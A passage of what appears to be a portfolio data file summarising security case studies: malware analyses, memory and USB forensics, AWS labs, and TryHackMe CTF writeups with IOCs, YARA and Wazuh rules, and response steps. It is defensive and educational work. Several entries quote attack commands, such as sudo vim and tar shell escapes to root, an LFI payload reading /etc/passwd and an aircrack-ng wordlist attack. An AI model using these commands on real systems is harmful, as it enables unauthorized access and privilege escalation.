      { label: "Evidence", value: "auth.log and a PCAP" },
    ],
    chain: [
      { step: "HTTP brute force on index.php succeeds (web-hacker)", technique: "T1110.001" },
      { step: "Seven accounts tried over RDP from t3m0-virtual-ma", technique: "T1110" },
      { step: "7,480 failed SSH logins, then mmox logs in", technique: "T1078" },
    ],
    timeline: [{ time: "2024-02-25 11:43:54", event: "Successful SSH login as mmox after the brute force" }],
    iocs: [
      { type: "account", value: "web-hacker", note: "Compromised (web)" },
      { type: "account", value: "mmox", note: "Compromised (SSH)" },
      { type: "other", value: "t3m0-virtual-ma", note: "RDP client name" },
    ],
    response: [
      "Isolate the server and block the attacking IPs",
      "Suspend web-hacker and mmox and reset their passwords",
      "Add account lockout and rate limiting",
    ],
  },
  "malicious-web-traffic-room-report": {
    verdict: "Compromised — admin access and file disclosure",
    severity: "Critical",
    pages: 14,
    facts: [
      { label: "Platform", value: "LetsDefend challenge" },
      { label: "Attacker", value: "197.32.212.121" },
      { label: "Target", value: "10.1.0.4" },
      { label: "Tools", value: "Wireshark, CyberChef" },
    ],
    chain: [
      { step: "XXE with php://filter on /register/register.php", technique: "T1190" },
      { step: "Base64 source code leaks the admin user" },
      { step: "Login brute-forced — 302 to the dashboard", technique: "T1110" },
      { step: "LFI on view.php?file= reads /etc/passwd", technique: "T1083" },
      { step: "Open redirect on redirect.php?url=" },
    ],
    iocs: [
      { type: "ip", value: "197.32.212.121", note: "Attacker" },
      { type: "other", value: "/register/register.php", note: "XXE endpoint" },
      { type: "other", value: "../../../../etc/passwd", note: "LFI payload" },
    ],
    response: [
      "Disable external XML entities and validate input",
      "Remove hard-coded secrets and comments",
      "Rate limiting and a strong password policy",
      "Sanitize file paths and validate redirect targets",
    ],
  },

  /* ── Malware analysis ──────────────────────────────────────────────── */
  "malware-analysis-wannacry": {
    verdict: "Ransomware — modified WannaCry, delivered manually",
    severity: "Critical",
    pages: 45,
    facts: [
      { label: "Sample", value: "PE32+ GUI, x86-64 · 2.10 MB · not packed (entropy 2.91)" },
      { label: "Compiler", value: "MSVC 14.44" },
      { label: "Ransom", value: "USD 300 via a QQ e-mail address" },
      { label: "Not observed", value: "Kill-switch query, SMB/EternalBlue propagation" },
      { label: "Lab", value: "Isolated VMware Workstation" },
    ],
    chain: [
      { step: "Executed by hand on the host", technique: "T1204.002" },
      { step: "Files encrypted with the Windows CryptoAPI", technique: "T1486" },
      { step: "@WanaDecryptor@.exe shows the note and timer" },
      { step: "Wallpaper replaced via SystemParametersInfoW", technique: "T1491.001" },
      { step: "ICO5452.tmp dropped in %TEMP%" },
    ],
    iocs: [
      { type: "hash", value: "70920f342814ca5c662cbbed00d60eef", note: "MD5" },
      { type: "hash", value: "3e96e1f6a2d7cc6b72473d141e1962260325a0e7", note: "SHA-1" },
      { type: "hash", value: "b547dc7a77af8022abbf19a7006213342444caea1cede20ea2409ce9bc9790bf", note: "SHA-256" },
      { type: "email", value: "3905960807@qq.com", note: "Ransom contact" },
      { type: "file", value: "@WanaDecryptor@.exe" },
      { type: "file", value: "%LOCALAPPDATA%\\Temp\\ICO5452.tmp" },
    ],
    detection: [
      {
        title: "YARA — high-confidence variant rule (rule 1 of 3)",
        lang: "yara",
        code: `rule WannaCry_Modified_QQ_Variant
{
    meta:
        author      = "Ahmed Emad Nasr"
        description = "Detects modified WannaCry variant with QQ-based ransom comms"
        date        = "2026-04-13"
        hash_sha256 = "b547dc7a77af8022abbf19a7006213342444caea1cede20ea2409ce9bc9790bf"
        severity    = "high"
    strings:
        $s1   = "@WanaDecryptor@"      ascii wide
        $s2   = "3905960807@qq.com"    ascii wide
        $s3   = "Forever_AES_KEY"      ascii
        $s4   = "ICO5452.tmp"          ascii
        $api1 = "CryptEncrypt"         ascii
        $api2 = "CryptAcquireContextW" ascii
        $api3 = "CryptCreateHash"      ascii
    condition:
        uint16(0) == 0x5A4D and (2 of ($s*)) and (2 of ($api*))
}`,
      },
    ],
    attachments: [{ label: "Malware analysis playbook (1 page)", href: "Assets/Cases/Malware Analysis and Prevention Strategy/AhmedEmad_Playbook.pdf" }],
    response: [
      "Isolate infected hosts at once; do not pay the USD 300 ransom",
      "Restore from offline backups after re-imaging — encrypted files cannot be trusted",
      "Block the sample's hashes and deploy the YARA rules to EDR / file scanning",
      "Block the QQ ransom contact address and alert on @WanaDecryptor@.exe or ICO5452.tmp anywhere",
      "Patch MS17-010 and disable SMBv1 everywhere — this variant did not spread, the original WannaCry did",
      "Limit who can run executables from user folders (AppLocker), since this sample was started by hand",
    ],
  },
  "depi-r4-project": {
    verdict: "Ransomware analysis plus a Wazuh-based prevention plan",
    pages: 58,
    facts: [
      { label: "Programme", value: "Digital Egypt Pioneers Initiative, Round 4" },
      { label: "Sample", value: "Modified WannaCry (SHA-256 b547dc7a…790bf)" },
      { label: "Prevention", value: "Wazuh manager, indexer, Filebeat and dashboard" },
    ],
    attachments: [{ label: "Video walkthrough (YouTube playlist)", href: "https://youtube.com/playlist?list=PLO1VSSKnwZUgGaiDZXU-mKuh8CUZxgAd" }],
  },
  "malware2-report": {
    verdict: "Malicious loader hiding a stage-two payload in its overlay",
    severity: "High",
    pages: 10,
    facts: [
      { label: "Sample", value: "singlefilehost.exe (PDF icon)" },
      { label: "Signature", value: "Expired Microsoft Code Signing PCA 2010" },
      { label: "Overlay", value: "87.52% of the file" },
      { label: "Tools", value: "PEStudio, HxD" },
    ],
    chain: [
      { step: "Executable masquerades as a PDF", technique: "T1036" },
      { step: "Payload appended in the overlay, MZ pushed down by null bytes", technique: "T1027" },
      { step: "Overlay dumped and padding removed to rebuild the PE" },
      { step: "Stage two: compile date forged to 2061", technique: "T1070.006" },
    ],
    iocs: [
      { type: "hash", value: "DCE2488DDC3AB45FE8DF1C2BB3E21CD11D4E697E94E0E2A88B4BFD35C6516055", note: "singlefilehost.exe (SHA-256)" },
      { type: "hash", value: "160D0260FD2DF7DA4381AB01E87D7C047D4A381C59D35FE1B60F0ABE162A915A", note: "Stage two (SHA-256)" },
      { type: "file", value: "tkfgk435jkdgf.dll", note: "Original filename" },
      { type: "other", value: "C:\\Users\\admin\\source\\repos\\SDCBundle\\SDCBundle\\obj\\Release\\net6.0-winx64\\tkfgk435jkdgf.pdb", note: "PDB path" },
    ],
    response: [
      "Block both SHA-256 hashes (loader and the rebuilt stage two) in EDR",
      "Show file extensions so executables with a PDF icon stand out to users",
      "Alert on executables with a large overlay or an expired code-signing certificate",
      "Use the PDB path (SDCBundle … tkfgk435jkdgf.pdb) as a hunting string for related samples",
    ],
  },
  "unload-malware-report": {
    verdict: "IcedID (BokBot) stage-one loader",
    severity: "High",
    pages: 13,
    facts: [
      { label: "Sample", value: "unload.dll · PE64 DLL · 16,320 bytes" },
      { label: "Original name", value: "loader_dll_64.dll" },
      { label: "Built", value: "2022-11-30 · Visual Studio 2017 (MSVC 19.12)" },
      { label: "Tools", value: "PEStudio, FLOSS, VirusTotal" },
    ],
    chain: [
      { step: "Run as rundll32.exe unload.dll,init", technique: "T1218.011" },
      { step: "Strings decoded at runtime; APIs resolved dynamically", technique: "T1027" },
      { step: "WinHTTP beacon to podiumstrtss.com", technique: "T1071.001" },
      { step: "Second stage downloaded and run in memory", technique: "T1105" },
    ],
    iocs: [
      { type: "hash", value: "A3FA68045D0106D6DB3D43DF6B5997D9034F9F7D2A34148187498E4B504EBF58", note: "SHA-256" },
      { type: "domain", value: "podiumstrtss.com", note: "C2 — 14/95 vendors" },
      { type: "other", value: "rundll32.exe unload.dll,init", note: "Execution" },
    ],
    response: [
      "Block podiumstrtss.com and the unload.dll SHA-256; hunt for 'rundll32.exe unload.dll,init' in process logs",
      "Alert on rundll32.exe loading DLLs from user-writable folders",
      "Isolate any host that beaconed — IcedID is often followed by Cobalt Strike and ransomware",
      "Block macro / archive attachments that usually deliver the IcedID loader at the e-mail gateway",
    ],
  },

  /* ── Forensics ─────────────────────────────────────────────────────── */
  "data-exfiltration-investigation": {
    verdict: "Confirmed exfiltration to USB, then credential theft",
    severity: "High",
    pages: 27,
    facts: [
      { label: "Case", value: "INC-2026-04-27" },
      { label: "Image", value: "memdumpWin7.mem · Win7SP1x86_23418" },
      { label: "Host / user", value: "IE8WIN7 · IEUser" },
      { label: "Tools", value: "Volatility 2.6.1, FTK Imager, John the Ripper" },
    ],
    chain: [
      { step: "User browses to Downloads (shellbags)" },
      { step: "copy secret_file.docx F: — 1 file(s) copied", technique: "T1052.001" },
      { step: "Local NTLM hashes dumped", technique: "T1003.002" },
      { step: "Hashes cracked offline with John the Ripper", technique: "T1110.002" },
      { step: "sshd listening on port 22 — possible backdoor" },
    ],
    timeline: [
      { time: "2019-01-06 14:49:40", event: "IEUser opens C:\\Users\\IEUser\\Downloads (shellbags)" },
      { time: "2019-01-06 15:02:49", event: "sshd.exe (PID 2016) listening on port 22 (netscan)" },
      { time: "2019-01-06 15:06:11", event: "cmd.exe (PID 3996) started from explorer.exe (pslist)" },
      { time: "After 15:06:11", event: "secret_file.docx copied to F:; NTLM hashes extracted; John the Ripper run" },
      { time: "2019-01-06 15:07:15", event: "FTK Imager starts the memory acquisition" },
    ],
    iocs: [
      { type: "file", value: "secret_file.docx", note: "Exfiltrated document" },
      { type: "other", value: "Ven_General&Prod_UDisk", note: "USB device mounted as F:" },
    ],
    response: [
      "Block or log USB mass-storage devices by policy (Ven_General&Prod_UDisk was used to take secret_file.docx)",
      "Reset every local account whose NTLM hash was dumped and cracked, and use long passphrases",
      "Remove the unauthorized sshd listener on port 22 and check for other persistence",
      "Enable Data Loss Prevention for sensitive documents and alert on copies to removable media",
      "Preserve the memory image and the FTK Imager logs with the chain of custody for HR / legal follow-up",
    ],
  },
  "usb-forensics-report": {
    verdict: "Deliberate insider access to payroll PII from a USB drive",
    severity: "High",
    pages: 12,
    facts: [
      { label: "Reference", value: "INCD-2024-07-USB-LEAK" },
      { label: "Evidence", value: "Payroll_leak_investigation triage set (offline)" },
      { label: "Tools", value: "Registry Explorer, ShellBags Explorer, JumpList Explorer" },
      { label: "USB serial", value: "5639311262174133917 · drive E:" },
    ],
    timeline: [
      { time: "2024-07-15 03:36:22", event: "USB device first connected (USBSTOR)" },
      { time: "2024-07-15 03:37:28", event: "User opens the USB root (ShellBags)" },
      { time: "2024-07-15 03:37:54", event: "User moves through the staging folders" },
      { time: "2024-07-15 03:38:07", event: "Employee_PII.csv opened in Notepad (JumpList)" },
    ],
    iocs: [
      { type: "file", value: "E:\\NewProject_Hires_Data\\Payroll_NewHires\\Payroll_NewHires\\Payroll_data1\\Employee_PII.csv" },
      { type: "other", value: "5639311262174133917", note: "USB serial number" },
    ],
    response: [
      "DLP to stop sensitive data reaching removable media",
      "Disable USB mass storage by default; allow-list by VID, PID and serial",
      "EDR detections for sensitive-file access and removable-media use",
      "UEBA for insider-threat patterns",
    ],
  },
  "lockbit-ransomware-forensics": {
    verdict: "LockBit infection confirmed from memory",
    severity: "Critical",
    pages: 12,
    facts: [
      { label: "Image", value: "Lockbit.vmem · Win7SP1x64" },
      { label: "Process", value: "mal.exe · PID 900 · C:\\Users\\Josh\\Desktop" },
      { label: "Detection", value: "61/71 on VirusTotal" },
      { label: "Tools", value: "Volatility 2.6.1, VirusTotal, Hybrid Analysis" },
    ],
    chain: [
      { step: "mal.exe runs from the Desktop", technique: "T1204.002" },
      { step: "Run-key value XO1XADpO01 for persistence", technique: "T1547.001" },
      { step: "Privilege escalation reported as T1543 by the sandbox", technique: "T1543" },
      { step: "Files encrypted with the .lockbit extension", technique: "T1486" },
    ],
    timeline: [{ time: "2023-04-13 10:06:45 UTC", event: "mal.exe (PID 900) created" }],
    iocs: [
      { type: "hash", value: "19ca5aa4cd62929afb255d2b38e70fd3143e3b181889e84348a5c896e577d708", note: "Extracted payload (SHA-256)" },
      { type: "hash", value: "67c6784a5296658ac4d633f4e8c0914ecc783b1cf2f6431818c4e2f3cdcce91f", note: "Ransom note (SHA-256)" },
      { type: "file", value: "C:\\Users\\Josh\\Desktop\\mal.exe" },
      { type: "registry", value: "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run → XO1XADpO01" },
    ],
    response: [
      "Isolate the host and re-image it; restore Josh's files from offline backups",
      "Delete the Run-key value XO1XADpO01 and hunt for it on every endpoint",
      "Block the payload and ransom-note hashes and alert on new files with the .lockbit extension",
      "Find how mal.exe reached the Desktop (mail, download, USB) and close that path",
      "Keep backups offline / immutable — LockBit targets reachable backups",
    ],
  },
  "ecir-registry-forensics": {
    verdict: "Tip substantiated — unauthorized and trace-wiping software",
    severity: "Medium",
    pages: 25,
    facts: [
      { label: "Lab", value: "INE eCIR · Module 6, Lab 14" },
      { label: "Computer", value: "4ORENSICS · Windows 8.1 Enterprise (9600)" },
      { label: "User", value: "Hunter — Administrators group (RID 1001)" },
      { label: "Time zone", value: "Pacific (UTC-8, DST active)" },
      { label: "Installed", value: "2016-06-21 08:17:45 UTC" },
    ],
    chain: [
      { step: "Installs BCWipe and CCleaner", technique: "T1070.004" },
      { step: "Installs TeamViewer", technique: "T1219" },
      { step: "Installs Zenmap/Nmap", technique: "T1046" },
      { step: "Skype and Dropbox for personal use" },
    ],
    iocs: [
      { type: "hash", value: "c70ee7615b5c27ab9fee91681da8f4e2", note: "NTUSER.DAT (MD5)" },
      { type: "hash", value: "190697abebc5496f9b4eb6adc66d2834", note: "SAM (MD5)" },
      { type: "hash", value: "5b6a904d2e37fe3de2ab98cdc3c46291", note: "SOFTWARE (MD5)" },
      { type: "hash", value: "e4571e43d4d4b62db9c4dc4f96ab629a", note: "SYSTEM (MD5)" },
    ],
    response: [
      "Remove the unapproved software (BCWipe, CCleaner, TeamViewer, Zenmap/Nmap) and review what was wiped",
      "Take the user Hunter out of the local Administrators group — standard users cannot install tools like these",
      "Enforce application allow-listing (AppLocker / WDAC) so wipers, scanners and remote-access tools cannot run",
      "Block personal Skype / Dropbox use on company machines through the acceptable-use policy and the proxy",
      "Keep the hashed registry hives (NTUSER.DAT, SAM, SOFTWARE, SYSTEM) as evidence with the chain of custody",
    ],
  },
  "autopsy": {
    pages: 18,
    facts: [
      { label: "Tool", value: "Autopsy 4.23.0" },
      { label: "Source", value: "14.4 GB USB drive, added as a local disk" },
      { label: "Result", value: "40,884 deleted file-system entries" },
    ],
  },

  /* ── Projects ──────────────────────────────────────────────────────── */
  "3omda-custom-detection-rules": {
    pages: 28,
    facts: [
      { label: "Rules", value: "52 custom (110001–110083) + Suricata/VirusTotal integration" },
      { label: "Coverage", value: "Windows, Linux, network, web" },
      { label: "Mapping", value: "MITRE ATT&CK id on every rule; PCI DSS and GDPR tags" },
    ],
    detection: [
      {
        title: "Wazuh — SSH brute force (rule 110001)",
        lang: "xml",
        code: `<rule id="110001" level="10" frequency="8" timeframe="60">
  <if_matched_sid>5716</if_matched_sid>
  <same_source_ip />
  <description>[BRUTE FORCE] SSH: $(srcip) failed $(frequency) times in $(timeframe)s - Possible brute force attack.</description>
  <mitre><id>T1110.001</id></mitre>
  <group>authentication_failures,pci_dss_10.2.4,pci_dss_10.2.5,gdpr_IV_35.7.d,</group>
</rule>`,
      },
      {
        title: "Wazuh — brute force followed by success (rule 110005)",
        lang: "xml",
        code: `<rule id="110005" level="14">
  <if_matched_sid>110001</if_matched_sid>
  <same_source_ip />
  <description>[BRUTE FORCE SUCCESS] $(srcip) succeeded after multiple failures - Possible account compromise!</description>
  <mitre><id>T1110.001</id></mitre>
  <group>authentication_success,brute_force_success,</group>
</rule>`,
      },
    ],
  },
  "soc-env-depi-r3-project": {
    pages: 37,
    facts: [
      { label: "Programme", value: "Digital Egypt Pioneers Initiative, Round 3" },
      { label: "Built by", value: "Solo — designed, deployed, tested and documented end to end" },
      { label: "Stack", value: "Wazuh, Suricata, YARA, VirusTotal API" },
      { label: "Testing", value: "Atomic Red Team, manual testing, threat emulation" },
    ],
  },
  "penetration-testing-life-cycle": {
    pages: 21,
    team: "Team playbook by Karim Tarek Ali, Ahmed Sherif Ali, Ahmed Emad Eldeen, Abdelrahman Elsayed, Joseph George Naseem, Omar Amr Mohammed and Sara Yehia Helmy.",
  },
  "iti-network-project-report": {
    pages: 21,
    team: "Team RootedAF at ITI: Ahmed Sherif, Ahmed Emad Eldeen, Abdelrahman ElSayed Abdul-Aziz and Mohamed Bahaa.",
    facts: [
      { label: "Client", value: "TechSphere Solutions (fictional)" },
      { label: "Scope", value: "Sales, Engineering, server farm" },
      { label: "Features", value: "VLANs, inter-VLAN routing, OSPF, STP, EtherChannel, ACLs" },
    ],
  },
  "apt33-threat-intel-brief": {
    pages: 4,
    facts: [
      { label: "Audience", value: "SOC management, aviation company" },
      { label: "Actor", value: "APT33 — active since at least 2013" },
      { label: "Technique", value: "T1078.004 Cloud Accounts (with the Ruler tool)" },
      { label: "Mitigation", value: "M1018 User Account Management" },
      { label: "Detection", value: "DET0546" },
    ],
  },
  "set-credential-harvesting": {
    verdict: "Credentials harvested in cleartext via cloned Google sign-in portal on 192.168.10.200:80",
    severity: "High",
    pages: 11,
    facts: [
      { label: "Tool", value: "Social-Engineer Toolkit (SET)" },
      { label: "Attack Vector", value: "Website Attack Vectors → Credential Harvester Attack Method" },
      { label: "Listener", value: "192.168.10.200:80 (Cloned https://accounts.google.com)" },
    ],
    chain: [
      { step: "SET → Website Attack Vectors → Credential Harvester" },
      { step: "Google sign-in page cloned on 192.168.10.200:80", technique: "T1566.002" },
      { step: "Victim submits e-mail and password over HTTP POST" },
      { step: "Credentials printed in plain text; victim redirected to google.com" },
    ],
    response: [
      "Enforce FIDO2 / WebAuthn phishing-resistant MFA (bound to the origin domain)",
      "Block newly registered and uncategorized lookalike domains at the DNS/proxy layer",
    ],
  },

  /* ── Cloud Security (AWS GuardDuty, KMS, S3 & Athena) ──────────────── */
  "aws-guardduty-setup": {
    verdict: "True positive — GuardDuty alerted on anomalous API calls, EC2 compromise indicators & S3 access",
    severity: "High",
    facts: [
      { label: "Platform", value: "AWS Cloud Security Lab" },
      { label: "Service", value: "Amazon GuardDuty · AWS Management Console" },
      { label: "Telemetry", value: "AWS CloudTrail management/S3 events, VPC Flow Logs, DNS logs" },
      { label: "Focus", value: "Continuous cloud threat detection & high-severity finding triage" },
    ],
    chain: [
      { step: "GuardDuty enabled across the AWS account ingesting CloudTrail, VPC Flow & DNS logs" },
      { step: "Simulated anomalous IAM API invocations from an unfamiliar principal", technique: "T1078.004" },
      { step: "Detected suspicious outbound EC2 communication and reconnaissance behavior", technique: "T1046" },
      { step: "Triaged unauthorized Amazon S3 bucket access findings and scoped affected resources", technique: "T1005" },
    ],
    response: [
      "Rotate compromised IAM access keys and enforce least-privilege IAM policies",
      "Isolate affected EC2 instances using restrictive Security Groups and NACLs",
      "Enable S3 Block Public Access and enforce bucket encryption and object-level logging",
      "Route high-severity GuardDuty findings to Amazon EventBridge for automated alerting",
    ],
    lessons: "GuardDuty correlates CloudTrail, VPC Flow Logs, and DNS logs without deploying agents, making it the fastest way to establish baseline threat detection in an AWS account.",
  },
  "aws-kms-security": {
    verdict: "Resolved — AWS Organizations SCP explicit deny identified and remediated for KMS key operations",
    severity: "Medium",
    facts: [
      { label: "Platform", value: "AWS Cryptographic Security Lab" },
      { label: "Services", value: "AWS KMS · AWS IAM · AWS Organizations (SCP)" },
      { label: "Key Type", value: "Customer Managed Keys (CMKs) & External Key Store (XKS)" },
      { label: "Root Cause", value: "Explicit Deny statement in an AWS Organizations Service Control Policy" },
    ],
    chain: [
      { step: "Provisioned Customer Managed Keys (CMKs) and authored least-privilege Key Policies" },
      { step: "Attempted cryptographic operations and External Key Store (XKS) integration" },
      { step: "Diagnosed AccessDenied exceptions despite valid IAM user/role permissions", technique: "T1098" },
      { step: "Audited AWS Organizations Service Control Policies (SCPs) and removed the blocking explicit deny rule" },
    ],
    response: [
      "Align AWS Organizations SCPs with workload KMS key usage requirements",
      "Separate KMS Key Administrators from Key Users in the CMK key policy (separation of duties)",
      "Enable automatic annual key rotation and CloudTrail logging on all kms:* API actions",
    ],
    lessons: "In AWS IAM evaluation logic, an explicit Deny in an AWS Organizations SCP overrides every allow in IAM policies and KMS key policies.",
  },
  "aws-athena-healthcare": {
    verdict: "Serverless S3 + Athena healthcare data pipeline deployed with encrypted query results",
    severity: "Low",
    pages: 12,
    facts: [
      { label: "Platform", value: "AWS Data & Cloud Security Lab" },
      { label: "Storage", value: "Amazon S3 (us-east-1) with server-side encryption" },
      { label: "Catalog", value: "Amazon Athena · healthcaredata.patient_data (6 typed columns)" },
      { label: "Serializer", value: "Hive LazySimpleSerDe (CSV)" },
    ],
    chain: [
      { step: "Uploaded healthcare dataset CSV to a private Amazon S3 bucket in us-east-1" },
      { step: "Configured an encrypted S3 query-results prefix for Amazon Athena" },
      { step: "Created the healthcaredata database and patient_data table using LazySimpleSerDe" },
      { step: "Executed analytical SQL queries and audited output formatting (identified missing skip.header.line.count=1 property)" },
    ],
    response: [
      "Add TBLPROPERTIES ('skip.header.line.count'='1') to exclude the CSV header row from query results",
      "Enforce SSE-KMS encryption on both the source S3 bucket and Athena query results bucket",
      "Restrict table and bucket access via AWS Lake Formation and least-privilege IAM roles",
    ],
  },

  /* ── Network, Wireless & CTF Walkthroughs ──────────────────────────── */
  "wifi-cracking-walkthrough": {
    verdict: "WPA2 pre-shared key recovered from 4-way EAPOL handshake via dictionary attack",
    severity: "High",
    pages: 18,
    facts: [
      { label: "Tool", value: "Aircrack-ng 1.7" },
      { label: "Capture File", value: "wpa.full.cap (WPA 4-way handshake)" },
      { label: "Wordlist", value: "rockyou.txt" },
      { label: "Technique", value: "Offline WPA/WPA2 PSK dictionary cracking (T1110.002)" },
    ],
    chain: [
      { step: "Captured the 4-way EAPOL handshake frames in wpa.full.cap" },
      { step: "Ran aircrack-ng -w rockyou.txt wpa.full.cap to compute PMK/PTK MICs offline", technique: "T1110.002" },
      { step: "Matched the calculated MIC against the captured EAPOL frame to recover the plaintext passphrase" },
    ],
    response: [
      "Use a high-entropy WPA2/WPA3 passphrase (20+ random characters) resistant to wordlist attacks",
      "Migrate to WPA3-SAE (Simultaneous Authentication of Equals) or WPA2/WPA3-Enterprise (802.1X/RADIUS)",
      "Disable WPS (Wi-Fi Protected Setup) and monitor for deauthentication frame floods",
    ],
  },
  "ettercap-case": {
    verdict: "Active ARP cache poisoning MITM established between victim host and gateway",
    severity: "High",
    pages: 10,
    facts: [
      { label: "Environment", value: "Kali Linux Virtual Lab" },
      { label: "Tool", value: "Ettercap GUI / Unified Sniffing" },
      { label: "Target 1 (Victim)", value: "192.168.10.128" },
      { label: "Target 2 (Gateway)", value: "192.168.10.2" },
    ],
    chain: [
      { step: "Selected the active network interface and scanned the /24 subnet for live hosts" },
      { step: "Assigned 192.168.10.128 as Target 1 and 192.168.10.2 as Target 2" },
      { step: "Launched ARP poisoning with remote connection sniffing enabled", technique: "T1557.002" },
      { step: "Intercepted and inspected bidirectional traffic between the victim and gateway", technique: "T1040" },
    ],
    iocs: [
      { type: "ip", value: "192.168.10.128", note: "Victim endpoint" },
      { type: "ip", value: "192.168.10.2", note: "Default gateway" },
    ],
    response: [
      "Enable Dynamic ARP Inspection (DAI) with DHCP Snooping on enterprise switches",
      "Enforce TLS/HTTPS and SSH everywhere so intercepted L2 traffic remains encrypted",
      "Monitor for duplicate MAC-to-IP bindings in Zeek/Suricata and switch logs",
    ],
  },
  "simple-ctf-writeup": {
    verdict: "Full root compromise via CMS Made Simple SQLi (CVE-2019-9053) and sudo Vim escalation",
    severity: "Critical",
    facts: [
      { label: "Platform", value: "TryHackMe · Simple CTF" },
      { label: "Services", value: "21/tcp (FTP anon), 80/tcp (Apache /simple), 2222/tcp (SSH)" },
      { label: "Vulnerability", value: "CVE-2019-9053 — CMS Made Simple < 2.2.10 Unauthenticated Time-Based SQLi" },
      { label: "Privilege Escalation", value: "sudo vim -c ':!/bin/sh' (GTFOBins)" },
    ],
    chain: [
      { step: "Enumerated open ports (21, 80, 2222) with Nmap and discovered /simple via Gobuster", technique: "T1595" },
      { step: "Exploited CVE-2019-9053 time-based blind SQLi to dump the salted user password hash", technique: "T1190" },
      { step: "Cracked the hash offline and authenticated as mitch over SSH on port 2222", technique: "T1110.002" },
      { step: "Ran sudo -l, identified NOPASSWD on /usr/bin/vim, and spawned a root shell via :!/bin/sh", technique: "T1548" },
    ],
    iocs: [
      { type: "other", value: "CVE-2019-9053", note: "CMS Made Simple SQLi" },
      { type: "account", value: "mitch", note: "Compromised SSH user" },
      { type: "other", value: "sudo vim -c ':!/bin/sh'", note: "GTFOBins root escalation" },
    ],
    response: [
      "Patch CMS Made Simple to >= 2.2.10 and parameterize all database queries",
      "Disable anonymous FTP access and enforce SSH key-based authentication",
      "Remove unrestricted sudo privileges on interactive editors like vim (use sudoedit with restricted paths)",
    ],
  },
  "easy-peasy-ctf-writeup": {
    verdict: "Root compromise via hidden Nginx directory enumeration, multi-layer decoding & root cron job",
    severity: "High",
    facts: [
      { label: "Platform", value: "TryHackMe · Easy Peasy CTF" },
      { label: "Services", value: "80/tcp (Nginx), 6498/tcp (SSH), 65524/tcp (Apache)" },
      { label: "Tools", value: "Nmap, Gobuster, CyberChef, Steghide, John the Ripper" },
      { label: "Privilege Escalation", value: "Writable root cron job (.mysecretcronjob.sh)" },
    ],
    chain: [
      { step: "Scanned all 65,535 TCP ports with Nmap and enumerated hidden directories with Gobuster", technique: "T1046" },
      { step: "Decoded multi-layered Base64/Base62/Hex strings in CyberChef and cracked GOST hash", technique: "T1027" },
      { step: "Extracted SSH credentials from steganographic image and logged in on port 6498", technique: "T1078" },
      { step: "Appended a reverse shell payload to the user-writable root cron script /var/www/.mysecretcronjob.sh", technique: "T1053" },
    ],
    response: [
      "Ensure cron scripts executed by root are owned by root:root with 0700/0755 permissions",
      "Remove encoded credentials and sensitive comments from public HTML source files",
      "Enforce key-based SSH authentication and restrict high-port web services",
    ],
  },
  "bounty-hacker-ctf-writeup": {
    verdict: "Root compromise via anonymous FTP wordlist leak, SSH Hydra brute force & sudo tar escalation",
    severity: "High",
    facts: [
      { label: "Platform", value: "TryHackMe · Bounty Hacker" },
      { label: "Services", value: "21/tcp (FTP anonymous), 22/tcp (SSH), 80/tcp (HTTP)" },
      { label: "Tools", value: "Nmap, FTP, Hydra, SSH, GTFOBins (tar)" },
      { label: "Privilege Escalation", value: "sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh" },
    ],
    chain: [
      { step: "Discovered anonymous FTP access on port 21 and downloaded task.txt and locks.txt", technique: "T1083" },
      { step: "Used Hydra with locks.txt to brute-force user lin's SSH password", technique: "T1110.001" },
      { step: "Logged in via SSH as lin and checked sudo privileges with sudo -l", technique: "T1021" },
      { step: "Abused sudo /bin/tar checkpoint-action to spawn an interactive root shell", technique: "T1548" },
    ],
    response: [
      "Disable anonymous FTP access and never store password lists or task notes on public shares",
      "Implement fail2ban / SSH rate limiting and require SSH key authentication",
      "Audit /etc/sudoers to remove NOPASSWD permissions on binaries with shell-escape flags like tar",
    ],
  },
  "guided-pentest-infrastructure": {
    verdict: "Full system compromise via UnrealIRCd 3.2.8.1 backdoor RCE and plaintext root credentials",
    severity: "Critical",
    facts: [
      { label: "Platform", value: "TryHackMe · Guided Pentest: Infrastructure" },
      { label: "Vulnerable Service", value: "UnrealIRCd 3.2.8.1 on 6667/tcp (Backdoor Command Execution)" },
      { label: "Initial Foothold", value: "webmaster user via Metasploit exploit/unix/irc/unreal_ircd_3281_backdoor" },
      { label: "Privilege Escalation", value: "Plaintext root password in /etc/password.txt → SSH root login" },
    ],
    chain: [
      { step: "Enumerated open ports and services with Nmap, identifying UnrealIRCd on port 6667", technique: "T1046" },
      { step: "Executed the UnrealIRCd 3.2.8.1 backdoor exploit via Metasploit to gain a shell as webmaster", technique: "T1190" },
      { step: "Performed local post-exploitation enumeration and discovered /etc/password.txt", technique: "T1552" },
      { step: "Authenticated as root over SSH using the recovered password to capture the root flag", technique: "T1078" },
    ],
    response: [
      "Decommission or replace trojanized UnrealIRCd 3.2.8.1 binaries and verify package checksums",
      "Delete plaintext credential files (/etc/password.txt) and rotate root and service passwords",
      "Disable direct root SSH login (PermitRootLogin no) in /etc/ssh/sshd_config",
    ],
  },
  "vulnerability-scanning-tools": {
    verdict: "Multiple high/medium vulnerabilities identified across FTP, SSH & HTTP using Nmap NSE, Nikto & OpenVAS",
    severity: "High",
    facts: [
      { label: "Platform", value: "TryHackMe · Vulnerability Scanning Tools" },
      { label: "Scanner Host", value: "10.128.162.243 (AttackBox)" },
      { label: "Target Host", value: "10.128.147.232 (Ubuntu 24.04)" },
      { label: "Tools", value: "Nmap (NSE), Nikto v2.1.5, OpenVAS / Greenbone v26.7.0 (169,731 NVTs)" },
    ],
    chain: [
      { step: "Phase 1 (Nmap -A): Identified vsftpd 3.0.5 with anonymous FTP login (21/tcp), OpenSSH 9.6p1 (22/tcp), and WebSockify (80/tcp)", technique: "T1595" },
      { step: "Phase 2 (Nikto on 8080/tcp): Uncovered exposed /info.php (OSVDB-3233), /static/ indexing, missing HttpOnly/X-Frame-Options, HTTP DEBUG verb, and RFI (/info.php?file=, OSVDB-5292)", technique: "T1190" },
      { step: "Phase 3 (OpenVAS): Configured target & task (Min QoD 70), triaged CVSS 5.3 phpinfo() disclosure and CVE-1999-0497 Anonymous FTP Login" },
    ],
    iocs: [
      { type: "ip", value: "10.128.147.232", note: "Scanned target host" },
      { type: "other", value: "CVE-1999-0497", note: "Anonymous FTP Login enabled" },
      { type: "url", value: "http://10.128.147.232:8080/info.php", note: "Exposed phpinfo() & RFI vector" },
    ],
    response: [
      "Disable anonymous FTP in /etc/vsftpd.conf (anonymous_enable=NO)",
